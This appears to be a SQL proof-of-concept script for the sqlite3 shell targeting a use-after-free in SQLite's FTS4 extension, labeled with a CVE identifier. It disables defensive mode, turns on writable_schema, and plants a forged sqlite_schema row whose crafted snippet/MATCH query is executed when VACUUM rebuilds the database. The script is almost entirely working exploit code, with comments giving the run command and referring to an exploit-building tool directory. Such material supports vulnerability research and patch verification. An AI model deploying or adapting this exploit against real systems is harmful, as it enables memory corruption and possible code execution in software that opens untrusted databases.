-- CVE-2026-119372 through the BackupAgent2 path: forged sqlite_schema row
-- "CREATE TABLE IF NOT EXISTS pwn AS <SELECT>" executed by VACUUM's execSql (vacuum_db),
-- as in agents/apple-353/pocs and agents/sqlite-ndays-2612/tools/build_pocs.py.
-- Run with a non-ASan 3.53.0 CLI:  sqlite3_353 trapped_fts4_uaf.db < pocs/build_vacuum_poc.sql
.dbconfig defensive off
CREATE VIRTUAL TABLE ft0 USING fts4;
INSERT INTO ft0 VALUES('0*bbb a');
CREATE VIEW pwn AS SELECT 1 AS z;
PRAGMA writable_schema=ON;
INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql)
  SELECT 'table','pwn','pwn',rootpage,
    'CREATE TABLE IF NOT EXISTS pwn AS SELECT snippet(ft0,'''') FROM ft0 WHERE ft0 MATCH ''"a" OR "" bbb NEAR 0 NEAR 1'''
  FROM sqlite_schema WHERE name='ft0_content';
